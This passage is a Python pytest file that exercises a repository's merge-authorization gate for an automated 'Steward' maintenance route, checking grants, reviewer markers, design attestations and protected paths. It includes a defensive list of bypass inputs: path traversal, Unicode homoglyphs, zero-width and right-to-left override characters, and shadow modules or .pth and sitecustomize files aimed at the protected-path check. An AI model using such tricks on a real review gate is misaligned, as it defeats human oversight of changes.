"""ADR-0001: the Steward one-shot profile and the two-layer floor.

Every rule is exercised against the SHIPPED policy file, with the refusal it
exists for and the change it is meant to let through. Fixtures only: nothing here
touches GitHub, permissions or the registry. Logins, SHAs and times are synthetic.
"""
from __future__ import annotations

import copy
import json
import subprocess
from pathlib import Path

import pytest
import yaml

from scripts import pr_merge_authorization as gate
from scripts.pr_merge_authorization import (
    WorkflowReader, WorkflowUnreadable, absoluteFloorMatches, buildSnapshot, collapse, contentKey, contentPathsFor,
    evaluate, loadPolicy, pathMatches, profileFloorMatches)

ROOT = Path(__file__).resolve().parents[1]
WORKFLOWS = ROOT / ".github" / "workflows"
HEAD, OLDHEAD, BASE = "a" * 40, "b" * 40, "c" * 40
NOW = "2026-12-23T00:00:00Z"
POLICY = json.loads((ROOT / ".github" / "merge-authorization.json").read_text(encoding="utf-8"))
PROFILE = POLICY["oneShot"]["profiles"]["steward-maintenance"]
RUN = "oneshot-0123456789ab"
GRANT = {"contract": "gaia-oneshot-grant-v1", "repository": "gaia-research/gaia-skill-tree", "runId": RUN,
         "profile": "steward-maintenance", "profileVersion": 1, "baseBranches": ["main"],
         "grantedAt": "2026-12-22T00:00:00Z", "expiresAt": "2026-12-29T00:00:00Z"}
TRAILERS = (f"Gaia-OneShot-Profile: steward-maintenance@1\nGaia-OneShot-Grant: #77\n"
            f"Gaia-OneShot-Run: {RUN}\nGaia-OneShot-Executor: executor-1\n")
CODE = ["scripts/exportGexf.py", "tests/test_graph.py"]  # neither guarded nor visitor-facing
ALLCHECKS = sorted(set(PROFILE["requiredChecks"]) | {n for e in PROFILE["conditionalChecks"] for n in e["checks"]})
PYTHONCHECKS = ["Test, Build, and Smoke Test", "Ruff Multi-Tier Lint Gate",
                "PR guards (vocabulary, taxonomy, version stamp, HTML sinks, licenses)", "Calibration Drift Gate"]


def marker(body, author="founder", at="2026-12-22T02:00:00Z", updated=None):
    return {"id": 9, "author": author, "createdAt": at, "updatedAt": updated or at, "body": body}


def review(reviewer="reviewer-1", verdict="approve", head=HEAD, **kw):
    return marker(f"<!-- gaia-oneshot-review v1 head={head} verdict={verdict} reviewer={reviewer} -->", **kw)


def design(reviewer="designer-1", verdict="none", basis="equivalent", head=HEAD, **kw):
    stated = f" basis={basis}" if basis is not None else ""
    return marker(f"<!-- gaia-oneshot-design v1 head={head} verdict={verdict}{stated} reviewer={reviewer} -->", **kw)


TWO = [review(), review("reviewer-2")]


def run(name, conclusion="success", status="completed", at="1", app=15368):
    return {"name": name, "headSha": HEAD, "status": status, "conclusion": conclusion, "startedAt": at, "appId": app}


def snapshot(files=None, comments=None, checks=None, statuses=None, contents=None, previous=(), **overrides):
    files = list(CODE if files is None else files)
    snap = {
        "pullRequest": {"state": "open", "isDraft": False, "headSha": HEAD, "baseSha": BASE,
                        "headRepo": "gaia-research/gaia-skill-tree", "baseRepo": "gaia-research/gaia-skill-tree",
                        "baseRef": "main", "changedFiles": len(files), "body": TRAILERS,
                        "headRef": "dev/steward-oneshot-77", "author": "founder"},
        "files": files, "previousFiles": list(previous), "filePatches": {},
        "fileStatuses": {**{f: "modified" for f in files}, **(statuses or {})},
        "fileContents": contents or {},
        "diffRange": {"baseSha": BASE, "headSha": HEAD},
        "recheck": {"headSha": HEAD, "baseSha": BASE, "baseRef": "main"},
        "baseRules": [{"type": "required_status_checks"}],
        "grantIssue": {
            "number": 77, "state": "open", "labels": ["oneshot:authorized"],
            "comments": [marker("```gaia-oneshot-grant\n" + json.dumps(GRANT) + "\n```", at="2026-12-22T00:01:00Z")],
            "labelEvents": [{"event": "labeled", "label": "oneshot:authorized", "actor": "founder",
                             "createdAt": "2026-12-22T00:02:00Z"}]},
        "prComments": [review()] if comments is None else comments,
        "checkRuns": [run(n) for n in ALLCHECKS] if checks is None else checks,
        "permissions": {"founder": "admin", "outsider": "read", "writer": "write"},
    }
    snap["pullRequest"].update(overrides.pop("pullRequest", {}))
    snap.update(overrides)
    return snap


def decide(snap, policy=POLICY, final=True, **kw):
    return evaluate(snap, policy, now=NOW, final=final, **kw)


def variant(**changes):
    policy = copy.deepcopy(POLICY)
    profile = policy["oneShot"]["profiles"]["steward-maintenance"]
    for key, value in changes.items():
        if value is None:
            profile.pop(key)
        else:
            profile[key] = value
    return policy


def allows(decision):
    assert decision.authorized, decision.reasons
    assert decision.route == "one-shot"
    return decision.receipt


def refuses(decision, fragment):
    assert not decision.authorized, decision.toJson()
    assert any(fragment in reason for reason in decision.reasons), decision.reasons


# --- the shipped profile lets ordinary maintenance through -----------------------

def testEngineeringRepairLandsWithReceipt():
    receipt = allows(decide(snapshot()))
    assert receipt["profile"] == "steward-maintenance" and receipt["runId"] == RUN and receipt["grantIssue"] == 77
    assert receipt["reviewers"] == ["reviewer-1"] and receipt["reviewer"] == "reviewer-1"
    assert receipt["design"] is None and receipt["guardPaths"] == []
    assert set(receipt["conditionalChecks"]) == set(PYTHONCHECKS[:3])


@pytest.mark.parametrize("files", [
    [".agents/skills/fuse/SKILL.md", ".claude/skills/fuse/SKILL.md"],
    ["docs/agents/domain.md", "docs/architecture/world-tree-model.md", "docs/en/NOTES.md", "DEV.md", "CHANGELOG.md"],
    ["founder/reports/steward-2026-12/RUN.md", "founder/handovers/x.md", "founder/MEMORY.md"],
    ["docs/graph/gaia.json", "docs/graph/gaia.svg", "docs/graph/gaia.gexf", "docs/api/v1/leaderboard.json",
     "docs/tree.md", "docs/sitemap.xml", "docs/u/mattpocock/index.html", "registry/registry.md",
     "skill-trees/mattpocock/skill-tree.md"],
    ["scripts/exportGexf.py", "scripts/environment/setup.sh"],
    ["docs/meta/2026-12-SWEEP.md", "docs/meta/posts.json"],
])
def testRepresentativeStewardDiffsLandWithOneReview(files):
    allows(decide(snapshot(files=files)))


def testBranchesAreTheGrantsOwn():
    allows(decide(snapshot(pullRequest={"headRef": "dev/steward-oneshot-77-ci"})))
    for head in ("dev/steward-oneshot-78", "dev/steward-oneshot-778", "dev/steward-integration", "dev/oneshot-77",
                 "dev/steward-oneshot-77/ci"):
        refuses(decide(snapshot(pullRequest={"headRef": head})), "not a branch of grant issue #77")


def testKillSwitchAndProfileRemovalStopTheRoute():
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["enabled"] = False
    refuses(decide(snapshot(), policy=policy), "switched off")
    policy = copy.deepcopy(POLICY)
    del policy["oneShot"]["profiles"]["steward-maintenance"]
    refuses(decide(snapshot(), policy=policy), "not on the one-shot allowlist")


def testClosingTheTrackingIssueEndsTheGrant():
    for state in ("closed", None, "OPEN"):
        snap = snapshot()
        snap["grantIssue"]["state"] = state
        refuses(decide(snap), "grant issue is not open")


def testAClosedIntakeIssueEndsACurationGrantToo():
    from tests.test_oneshot_merge_gate import decide as curationDecide, snapshot as curationSnapshot
    snap = curationSnapshot()
    snap["grantIssue"]["state"] = "closed"
    refuses(curationDecide(snap), "grant issue is not open")


@pytest.mark.parametrize("body", [
    "gaia-oneshot-revoke", "gaia-oneshot-revoke\r\nstop now", "Stopping this.\r\ngaia-oneshot-revoke\r\n",
    "Stop.\rgaia-oneshot-revoke\r", "`gaia-oneshot-revoke`", f"  `gaia-oneshot-revoke {RUN}`\r\n",
    f"gaia-oneshot-revoke {RUN}", "```\r\ngaia-oneshot-revoke\r\n```", f"gaia-oneshot-revoke `{RUN}`"])
def testRevokeCommentIsReadAsPeopleTypeIt(body):
    snap = snapshot()
    snap["grantIssue"]["comments"].append(marker(body))
    refuses(decide(snap), "admin revoke marker")


@pytest.mark.parametrize("body", [
    "To stop this, comment `gaia-oneshot-revoke`.", "gaia-oneshot-revoke oneshot-ffffffffffff", "see gaia-oneshot-revoke"])
def testMentioningTheRevokeMarkerDoesNotRevoke(body):
    snap = snapshot()
    snap["grantIssue"]["comments"].append(marker(body))
    allows(decide(snap))


def testCrlfBodiesReadLikeAnyOther():
    allows(decide(snapshot(pullRequest={"body": "Landing.\r\n\r\n" + TRAILERS.replace("\n", "\r\n")})))
    doubled = TRAILERS.replace("\n", "\r\n") + "Gaia-OneShot-Run: oneshot-ffffffffffff\n"
    refuses(decide(snapshot(pullRequest={"body": doubled})), "more than once")


REVIEWTEXT = f"<!-- gaia-oneshot-review v1 head={HEAD} "


@pytest.mark.parametrize("body", [
    REVIEWTEXT + "verdict=reject reviewer=rev-b -->", REVIEWTEXT + "verdict=Changes reviewer=rev-b -->",
    REVIEWTEXT + "verdict=changes reviewer=rev b -->", REVIEWTEXT + "verdict=changes reviewer=rev-b reason=x -->",
    REVIEWTEXT + "verdict=changes", REVIEWTEXT.upper() + "VERDICT=CHANGES REVIEWER=B -->",
    f"<!-- gaia-oneshot-review v2 head={HEAD} verdict=changes reviewer=b -->",
    f"<!-- gaia-oneshot-review head: {HEAD[:9]}, verdict: changes -->",
    f"<!--\r\ngaia-oneshot-review v1\r\nhead = {HEAD}\r\nverdict=changes reviewer=b -->",
    f"<!-- gaia-oneshot-design v1 head={HEAD} verdict=design basis=new layout reviewer=d2 -->",
    f"<!-- gaia-oneshot-design v1 head={HEAD} verdict=Design reviewer=d2 -->",
])
def testAnUnreadableMarkerForThisHeadBlocksUntilItIsDeleted(body):
    bad = marker(body, at="2026-12-22T03:00:00Z")
    good = [review(), design()]
    decision = decide(snapshot(files=["docs/js/atlas-core.js"], comments=[*good, bad]))
    refuses(decision, "unreadable")
    refuses(decision, "delete that comment")
    later = [review(at="2026-12-22T04:00:00Z"), design(at="2026-12-22T04:00:00Z")]
    refuses(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[*good, bad, *later])), "unreadable")
    outsider = {**bad, "author": "outsider"}
    allows(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[*good, outsider])))


@pytest.mark.parametrize("body", [
    "Please post a gaia-oneshot-review marker once CI is green.", "`gaia-oneshot-design` is still missing.",
    f"Reviewed {HEAD}, all good.", f"<!-- gaia-oneshot-review v1 head={OLDHEAD} verdict=reject reviewer=b -->",
    f"The gaia-oneshot-review marker is above. --> The head is {HEAD}.",
])
def testProseAboutMarkersDoesNotBlock(body):
    allows(decide(snapshot(comments=[review(), marker(body)])))


def testAnUnreadableReviewMarkerBlocksCurationToo():
    from tests.test_oneshot_merge_gate import decide as curationDecide, review as curationReview, snapshot as curationSnapshot
    bad = marker(REVIEWTEXT + "verdict=reject reviewer=rev-b -->")
    refuses(curationDecide(curationSnapshot(prComments=[curationReview(), bad])), "unreadable review marker")


def testMixedDiffTakesTheStrictestGate():
    refuses(decide(snapshot(files=CODE + ["packages/cli-npm/cli/index.js"])), "one-shot floor")
    refuses(decide(snapshot(files=CODE + ["registry/nodes/basic/pixel-art.json"])), "outside profile")


# --- absolute floor ----------------------------------------------------------------

ABSOLUTE = [
    ".github/merge-authorization.json", ".github/actions/setup/action.yml", ".github/CODEOWNERS", "CODEOWNERS",
    "docs/CODEOWNERS", ".github/workflows/steward-build-claude.lock.yml", ".github/workflows/steward-build-claude.md",
    ".github/workflows/new.yaml", ".github/aw/actions-lock.json",
    "scripts/pr_merge_authorization.py", "tests/test_pr_merge_authorization.py", "tests/test_oneshot_merge_gate.py",
    "tests/test_steward_oneshot_gate.py", "tests/test_steward_oneshot_land.py", "tests/test_auto_merge_workflow.py",
    "tests/test_oneshot_ledger.py", "src/gaia_cli/oneshot.py", "src/gaia_cli/commands/dev/oneshotCmd.py",
    "founder/steward/POLICY.yaml", "founder/steward/decisions/x.json", "founder/steward/pr-producers.json",
    "src/gaia_cli/steward/policy.py", "src/gaia_cli/steward/calibrationroute.py",
    "src/gaia_cli/steward/issuehygiene/hygienepolicy.py", "src/gaia_cli/steward/issuehygiene/authority.py",
    "src/gaia_cli/steward/prmaintenance/policy.py", "src/gaia_cli/steward/prmaintenance/producers.py",
    "src/gaia_cli/steward/prmaintenance/gate.py",
    "founder/STEWARD.md", "founder/ONESHOT_RATIFICATION_2026-12-20.md", "founder/ENDGAME - SCHEMA.md",
    "docs/adr/0001-steward-one-shot.md", "CLAUDE.md", "AGENTS.md", "GEMINI.md", "META.md", "src/gaia_cli/AGENTS.md",
    "src/gaia_cli/steward/CLAUDE.md", "scripts/GEMINI.md", ".agents/skills/x/AGENTS.md", "tests/CLAUDE.md",
    "GOVERNANCE.md", "CONTEXT.md", "SECURITY.md", "CONTRIBUTING.md", "LICENSE", "PATENTS.md", "PRIVACY.md", "PRODUCT.md",
    "registry/schema/meta.json", "docs/schema/meta.json", "src/gaia_cli/data/registry/schema/run.py",
    "src/gaia_cli/data/registry/schema/CLAUDE.md", "src/gaia_cli/data/registry/benchmark-sources.json",
    "src/gaia_cli/data/curation/principles.json", "src/gaia_cli/data/new/x.json",
    "src/gaia_cli/data/trust/sigstore-trusted-root.jsonl",
    "src/gaia_cli/trustMagnitude.py", "src/gaia_cli/grading.py", "src/gaia_cli/taxonomy.py", "src/gaia_cli/origin.py",
    "src/gaia_cli/frozen.py", "src/gaia_cli/authz.py", "src/gaia_cli/evidence.py", "src/gaia_cli/promotion.py",
    "src/gaia_cli/curation/authorization.py", "src/gaia_cli/benchmarkCatalog.py", "src/gaia_cli/structuralGraph.py",
    "src/gaia_cli/suiteMembership.py", "src/gaia_cli/registryMaps.py", "src/gaia_cli/redaction.py",
    "scripts/generateNamedIndex.py", "src/gaia_cli/versioning.py", "tests/test_validate.py", "scripts/sync_bundled_schemas.py",
    "src/gaia_cli/steward/campaigns.py", "src/gaia_cli/steward/prmaintenance/executor.py",
    "src/gaia_cli/steward/prmaintenance/coordination.py", "src/gaia_cli/steward/prmaintenance/cli.py",
    "src/gaia_cli/steward/issuehygiene/executor.py", "src/gaia_cli/steward/issuehygiene/closure.py",
    "src/gaia_cli/steward/issuehygiene/questions.py",
    ".agents/skills/x/CLAUDE.local.md", "src/gaia_cli/AGENTS.override.md", ".claude/settings.json", ".claude/agents/a.md",
    ".agents/skills/x/.claude/settings.json", ".agents/plugins/p.json", "scripts/.codex/config.toml",
    # what Python would import instead of a floored module, and compiled files anywhere
    "src/gaia_cli/trustMagnitude/__init__.py", "src/gaia_cli/authz/__init__.py", "src/gaia_cli/oneshot/__init__.py",
    "src/gaia_cli/steward/policy/__init__.py", "src/gaia_cli/commands/dev/oneshotCmd/__init__.py",
    "src/gaia_cli/trustMagnitude.abi3.so", "src/gaia_cli/grading/__init__.pyc", "src/gaia_cli/origin.pyi",
    "src/gaia_cli/trustMagnitude/deep/data.txt", "scripts/pr_merge_authorization/__init__.py", "scripts/generateNamedIndex.pyc",
    "scripts/yaml/__init__.pyc", "scripts/yaml/__init__.abi3.so", "tests/yaml/__init__.pyc", "scripts/json.so",
    "src/gaia_cli/x.pyd", "src/gaia_cli/__pycache__/registry.cpython-312.pyc", "scripts/a.pth", "scripts/sitecustomize.py",
    "pyproject.toml", "uv.lock", "package.json", "scripts/steward-browser/package-lock.json", "wrangler.toml",
    "worker/index.js", "workers/x.js", ".githooks/pre-commit", ".mcp.json", "scripts/compress-assets.requirements.txt",
    "tests/pytest.ini", "scripts/.gitattributes",
    "docs/css/tokens.css", ".agents/skills/x/a.css", "docs/og/a.json", "docs/assets/readme.txt",
    "docs/badges/registry.json", "docs/badges/_assets/a/b.svg", "docs/meta/reports/tree.svg", "founder/reports/shot.png",
    "tests/fixtures/x.woff2", "DESIGN.md", "docs/js/mounts.js", "docs/js/site-nav.js",
]


@pytest.mark.parametrize("path", ABSOLUTE)
def testAbsoluteFloorRefusesEvenWhenThePolicyListsEverything(path):
    everything = ["**"]
    policy = variant(paths=everything, floorExceptions=everything, workflowPaths=everything, frontendPaths=everything)
    snap = snapshot(files=CODE + [path], comments=[review(), review("reviewer-2"), design()])
    refuses(decide(snap, policy=policy), "absolute floor")
    refuses(decide(snap), "one-shot floor")


@pytest.mark.parametrize("path", [
    "claude.MD", "Founder/Steward/policy.yaml", "docs/JS/Site-Nav.js", "SRC/gaia_cli/authz.py", "docs/x.CSS", "docs/x.PnG",
    "ＣＬＡＵＤＥ.md", "scripts/pr_merge_authorization.ｐｙ", "founder/steward/POLICY\u200b.yaml",
    "docs/adr/a\nb.md", "scripts/../CLAUDE.md", "./CLAUDE.md", "/CLAUDE.md", "scripts\\pr_merge_authorization.py",
    "scripts//x.py", "scripts/x.py ", "scripts/\u202egpj.py", "scripts/./x.py",
])
def testAbsoluteFloorCatchesSpellingTricks(path):
    assert absoluteFloorMatches(path)
    refuses(decide(snapshot(files=CODE + [path]), policy=variant(paths=["**"], floorExceptions=["**"])), "absolute floor")


def testRenamingAFileOffTheAbsoluteFloorRefuses():
    snap = snapshot(files=["scripts/gate_old.py"], previous=["scripts/pr_merge_authorization.py"],
                    statuses={"scripts/gate_old.py": "renamed"})
    refuses(decide(snap), "absolute floor")


def testAbsoluteFloorExceptionsArePinned():
    assert gate.ABSOLUTEFLOOREXCEPTIONS == (
        "founder/MEMORY.md", "docs/graph/gaia.svg", "docs/badges/index.html", "src/gaia_cli/CLAUDE.md",
        "src/gaia_cli/GEMINI.md", "src/gaia_cli/data/registry/schema/**/*.json")
    for odd in ("founder/memory.md", "src/gaia_cli/claude.md", "src/gaia_cli/data/registry/Schema/meta.json"):
        assert absoluteFloorMatches(odd), "an odd spelling is not the excepted file"


MIRROR = "src/gaia_cli/data/registry/schema/meta.json"


@pytest.mark.parametrize("path", [
    MIRROR, "src/gaia_cli/data/registry/schema/evidence/benchmark-result.schema.json",
    "src/gaia_cli/CLAUDE.md", "src/gaia_cli/GEMINI.md"])
def testSchemaMirrorAndDeveloperReferencesLandWithTwoReviewers(path):  # and see testMirrorMayOnlyBeModified
    refuses(decide(snapshot(files=[path])), "only 1 of 2")
    receipt = allows(decide(snapshot(files=[path], comments=[review(), review("reviewer-2")])))
    assert receipt["guardPaths"] == [path]
    assert "Test, Build, and Smoke Test" in receipt["conditionalChecks"]  # the job that proves mirror parity
    curation = copy.deepcopy(POLICY)
    curation["oneShot"]["profiles"]["curation-full-pipeline"]["paths"].append("src/**")
    oneShot = loadPolicy(curation)[0]["oneShot"]
    assert profileFloorMatches(path, oneShot, oneShot["profiles"]["curation-full-pipeline"])


@pytest.mark.parametrize("canonical", ["registry/schema/meta.json", "docs/schema/meta.json"])
def testMirrorTogetherWithACanonicalSchemaRefuses(canonical):
    refuses(decide(snapshot(files=[MIRROR, canonical], comments=[review(), review("reviewer-2")])), "absolute floor")


def testUnattendedRouteCannotLandTheGatesOwnTests():
    for path in ("tests/test_steward_oneshot_gate.py", "tests/test_oneshot_merge_gate.py"):
        decision = decide(snapshot(files=[path], pullRequest={"body": "no trailers"}))
        refuses(decision, "absolute floor")
    assert decide(snapshot(files=["tests/test_graph.py"], pullRequest={"body": "none"})).route == "unattended"


def testTrackedFilesCurationProfilesListAreNeverOnTheAbsoluteFloor():
    """The new layer changes nothing for the profiles of 2026-12-20."""
    tracked = subprocess.run(["git", "ls-files", "-z"], cwd=ROOT, capture_output=True, text=True, check=True).stdout
    policy, problems = loadPolicy(POLICY)
    assert problems == []
    for name in ("curation-full-pipeline", "generated-artifact-sync"):
        profile = policy["oneShot"]["profiles"][name]
        assert not profile["hasControls"] and not profile["floorExceptions"]
        for path in filter(None, tracked.split("\0")):
            if pathMatches(path, profile["paths"]):
                assert profileFloorMatches(path, policy["oneShot"], profile) == gate.floorMatches(
                    path, policy["oneShot"]["floorPaths"]), path
                assert not absoluteFloorMatches(path), path


def testEveryFlooredModuleHasItsShadowFormsFloored():
    for pattern in gate.ABSOLUTEFLOOR:
        if pattern.endswith(".py") and "*" not in pattern:
            stem = pattern[:-3]
            for form in (f"{stem}/__init__.py", f"{stem}/x/y.txt", f"{stem}.cpython-312-x86_64-linux-gnu.so", f"{stem}.pyi",
                         f"{stem.upper()}/__init__.py"):
                assert absoluteFloorMatches(form), form


def importsOf(path):
    """Repository files a module imports, by static reading."""
    import ast
    source = ROOT / path
    package = list(Path(path).with_suffix("").parts[1:-1]) if path.startswith("src/") else []
    names = set()
    for node in ast.walk(ast.parse(source.read_text(encoding="utf-8"))):
        if isinstance(node, ast.Import):
            names.update(alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            above = package[:len(package) - node.level + 1] if node.level else []
            module = ".".join([*above, *([node.module] if node.module else [])])
            names.update([module, *(f"{module}.{alias.name}" for alias in node.names)])
    found = set()
    for name in filter(None, names):
        parts = name.split(".")
        for base in ("src", "scripts"):
            for candidate in (Path(base, *parts).with_suffix(".py"), Path(base, *parts, "__init__.py")):
                if (ROOT / candidate).is_file():
                    found.add(candidate.as_posix())
    return found


def testWhatAFlooredModuleImportsIsFlooredOrGuarded():
    """The trust engine, authorization and Steward ceilings are only as fixed as what they import."""
    tracked = subprocess.run(["git", "ls-files", "src/*.py", "scripts/*.py"], cwd=ROOT, capture_output=True, text=True,
                             check=True).stdout.splitlines()
    floored = [f for f in tracked if absoluteFloorMatches(f)]
    assert "src/gaia_cli/trustMagnitude.py" in floored and "scripts/generateNamedIndex.py" in floored
    loose = {f: sorted(d for d in importsOf(f) if not absoluteFloorMatches(d) and not pathMatches(d, PROFILE["guardPaths"]))
             for f in floored}
    assert {f: d for f, d in loose.items() if d} == {}


def testScriptsThatPrivilegedWorkflowsRunAreGuardedOrFloored():
    import re
    runs = {}
    for path in WORKFLOWS.glob("*.yml"):
        if path.name.endswith(".lock.yml"):
            continue
        text = path.read_text(encoding="utf-8")
        if path.name in gate.TIMEOUTONLYWORKFLOWS or gate.holdsPrivilege(WorkflowReader(text).read()):
            live = "\n".join(line for line in text.split("\n") if not line.lstrip().startswith("#"))
            named = re.findall(r"(?<![\w/])(scripts/[\w./-]+\.(?:py|sh|js|mjs|ts))\b", live)
            named += [m.replace(".", "/") + ".py" for m in re.findall(r"-m (scripts\.[\w.]+)", live)]
            runs.update({script: path.name for script in named if (ROOT / script).is_file()})
    assert "scripts/assemble_gaia.py" in runs and "scripts/upstream_watcher/watcher.py" in runs
    assert {s: w for s, w in runs.items()
            if not absoluteFloorMatches(s) and not pathMatches(s, PROFILE["guardPaths"])} == {}


@pytest.mark.parametrize("name", ["docs/meta/a.xht", "docs/meta/a.xml", "docs/reports/a.shtml", "docs/meta/a.pdf",
                                  "docs/meta/a.mp4", "docs/reports/x/a.wasm"])
def testReportFoldersTakeOnlyKnownTypes(name):
    refuses(decide(snapshot(files=[name], comments=[*TWO, design(basis="generated")])), "outside profile")


# --- default floor and its exceptions -------------------------------------------------

def testDefaultFloorStillBindsWhereTheProfileHasNoException():
    refuses(decide(snapshot(files=CODE + ["Taskfile.yml"]), policy=variant(paths=["**"])), "one-shot floor")
    refuses(decide(snapshot(), policy=variant(floorExceptions=None)), "one-shot floor")


def testExceptionsHelpOnlyTheirOwnProfile():
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["profiles"]["curation-full-pipeline"]["paths"].append("src/**")
    loaded, _ = loadPolicy(policy)
    oneShot = loaded["oneShot"]
    assert profileFloorMatches("src/gaia_cli/graph.py", oneShot, oneShot["profiles"]["curation-full-pipeline"])
    assert not profileFloorMatches("src/gaia_cli/graph.py", oneShot, oneShot["profiles"]["steward-maintenance"])


@pytest.mark.parametrize("added,path", [
    ("scripts/buildSkillsIndex.py", "scripts/buildSkillsIndex.py"), ("scripts/build*.py", "scripts/buildSkillsIndex.py"),
    ("**/*.html", "docs/about.html")])
def testPolicyAddedFloorPathsCannotBeExcepted(added, path):
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["floorPaths"] = [added]
    snap = snapshot(files=["scripts/exportGexf.py", path], comments=[review(), design()])
    allows(decide(snap))
    refuses(decide(snap, policy=policy), "one-shot floor")


def testCaseVariantOfAnExceptedPathStaysFloored():
    refuses(decide(snapshot(files=["Src/gaia_cli/graph.py"])), "one-shot floor")


# --- profile shape --------------------------------------------------------------------

@pytest.mark.parametrize("key,value", [
    ("floorExceptions", "src/**"), ("floorExceptions", []), ("guardPaths", [1]), ("guardPaths", []),
    ("frontendPaths", {"a": 1}), ("workflowPaths", [""]), ("modifyOnlyPaths", "x"),
    ("conditionalChecks", {"paths": ["a"], "checks": ["b"]}), ("conditionalChecks", [{"paths": ["a"]}]),
    ("conditionalChecks", [{"paths": [], "checks": ["b"]}]), ("conditionalChecks", [{"paths": ["a"], "checks": ["b"], "if": 1}]),
    ("requireAllChecksComplete", "yes"), ("requireIndependentReview", False),
    ("guardPath", ["scripts/**"]), ("waiveReview", True),
])
def testUnknownOrMalformedProfileKeysFailClosed(key, value):
    policy = variant(**{key: value})
    assert loadPolicy(policy)[0] is None
    refuses(decide(snapshot(), policy=policy), "steward-maintenance")


# --- guard paths ------------------------------------------------------------------------

GUARDED = ["scripts/validate.py", "scripts/check_ruff.py", "src/gaia_cli/steward/sensors.py",
           "src/gaia_cli/commands/dev/calibrate.py", "src/gaia_cli/impl.py", "tests/upstream/conftest.py",
           ".agents/skills/gaia-steward-full/SKILL.md", "founder/steward/routines/heartbeat.md",
           "founder/steward/README.md", "registry/named/mattpocock/grill-me.md", "scripts/lint/ruff-baseline.json"]


@pytest.mark.parametrize("path", GUARDED)
def testGuardPathNeedsTwoReviewers(path):
    files = CODE + [path]
    refuses(decide(snapshot(files=files)), "only 1 of 2 independent reviewers")
    receipt = allows(decide(snapshot(files=files, comments=[review(), review("reviewer-2", at="2026-12-22T03:00:00Z")])))
    assert receipt["reviewers"] == ["reviewer-1", "reviewer-2"] and receipt["guardPaths"] == [path]


@pytest.mark.parametrize("second", [
    review("REVIEWER-1", at="2026-12-22T03:00:00Z"),  # the same reviewer in another case
    review("executor-1"), review("Executor-1"),  # the executor
    review("reviewer-2", head=OLDHEAD),  # a review of an older head
    review("reviewer-2", author="outsider"),  # no write permission
])
def testSecondGuardReviewMustBeAnotherPersonOnThisHead(second):
    refuses(decide(snapshot(files=CODE + [GUARDED[0]], comments=[review(), second])), "only 1 of 2")


@pytest.mark.parametrize("path", [
    "scripts/yaml.py", "scripts/yaml/__init__.py", "scripts/lib/requests.py", "scripts/deep/er/tool.sh", "tests/pytest.py",
    "tests/yaml/__init__.py", "scripts/YAML.PY", "src/gaia_cli/newModule.py", "src/gaia_cli/json/__init__.py"])
def testAnAddedCodeFileIsGuardCode(path):
    refuses(decide(snapshot(files=[path], statuses={path: "added"})), "only 1 of 2")
    allows(decide(snapshot(files=[path], statuses={path: "added"}, comments=TWO)))
    refuses(decide(snapshot(files=[path], statuses={path: None})), "only 1 of 2")


def testRenamingOntoANewNameIsGuardCode():
    snap = snapshot(files=["scripts/yaml.py"], previous=["scripts/exportGexf.py"], statuses={"scripts/yaml.py": "renamed"})
    refuses(decide(snap), "only 1 of 2")


@pytest.mark.parametrize("path,status", [
    ("scripts/buildSkillsIndex.py", "modified"), ("scripts/buildSkillsIndex.py", "removed"), ("tests/test_new.py", "added")])
def testOtherScriptAndTestChangesStillNeedOneReviewer(path, status):
    allows(decide(snapshot(files=CODE + [path], statuses={path: status})))


def testAnUnlistedModuleOfTheCliStillNeedsTwoReviewers():
    refuses(decide(snapshot(files=["src/gaia_cli/windowsLinks.py"])), "only 1 of 2")


def testGuardMatchingIgnoresCase():
    policy = variant(guardPaths=["SCRIPTS/exportgexf.py"])
    refuses(decide(snapshot(files=["scripts/exportGexf.py"]), policy=policy), "only 1 of 2")


def testEachReviewersNewestVerdictCounts():
    files = CODE + [GUARDED[0]]
    objection = review("reviewer-3", "changes", at="2026-12-22T01:00:00Z")
    comments = [review(), review("reviewer-2"), objection]
    refuses(decide(snapshot(files=files, comments=comments)), "by reviewer-3 requests changes")
    # The objection holds for an unguarded diff too, and only its author can withdraw it.
    refuses(decide(snapshot(comments=[objection, review()])), "by reviewer-3 requests changes")
    allows(decide(snapshot(files=files, comments=comments + [review("Reviewer-3", at="2026-12-22T05:00:00Z")])))
    refuses(decide(snapshot(comments=[review(), review(verdict="changes")])), "requests changes")  # same instant


def testEditedOrSelfPostedReviewBlocks():
    edited = review("reviewer-2", updated="2026-12-22T09:00:00Z")
    refuses(decide(snapshot(files=CODE + [GUARDED[0]], comments=[review(), edited])), "was edited")
    snap = snapshot(comments=[review(author="writer")], pullRequest={"author": "writer"})
    refuses(decide(snap), "posted by the pull request's author")
    refuses(decide(snapshot(comments=[review("executor-1")])), "self-review")
    refuses(decide(snapshot(comments=[])), "stale or missing review")


# --- design attestation ---------------------------------------------------------------------

FRONTEND = ["docs/js/atlas-core.js", "docs/meta/2026-10-YGGDRASIL-IV/data.frag", "docs/badges/index.html",
            "docs/samples/nav.html", "scripts/generateOgCards.py", "scripts/atlas/prerender.mjs",
            "scripts/build_docs.py", "scripts/injectJsonLd.py", "scripts/contentEngine/templates/report.html.j2",
            "src/gaia_cli/graph.py", "src/gaia_cli/tui/tokens.py"]


@pytest.mark.parametrize("path", FRONTEND)
def testFrontendSourceNeedsADesignAttestation(path):
    refuses(decide(snapshot(files=[path], comments=TWO)), "no design attestation")
    receipt = allows(decide(snapshot(files=[path], comments=[*TWO, design(basis="equivalent,accessibility")])))
    assert receipt["design"] == {"verdict": "none", "basis": ["equivalent", "accessibility"], "reviewer": "designer-1"}
    assert receipt["frontendPaths"] == [path]


@pytest.mark.parametrize("comment,fragment", [
    (design("executor-1"), "executor's own"), (design("EXECUTOR-1"), "executor's own"),
    (design(head=OLDHEAD), "no design attestation"), (design(author="outsider"), "no design attestation"),
    (design(updated="2026-12-22T09:00:00Z"), "was edited"),
    (design(basis=None), "basis must be"), (design(basis="looks-fine"), "basis must be"),
    (design(basis="equivalent,"), "basis must be"), (design(basis="factual,factual"), "basis must be"),
    (design(basis="equivalent,taste"), "basis must be"),
    (design(verdict="design"), "carries a design decision"), (design(verdict="design", basis=None), "carries a design decision"),
])
def testDesignAttestationRules(comment, fragment):
    refuses(decide(snapshot(files=[FRONTEND[0]], comments=[review(), comment])), fragment)


def testADesignVerdictBlocksUntilItsAuthorWithdrawsIt():
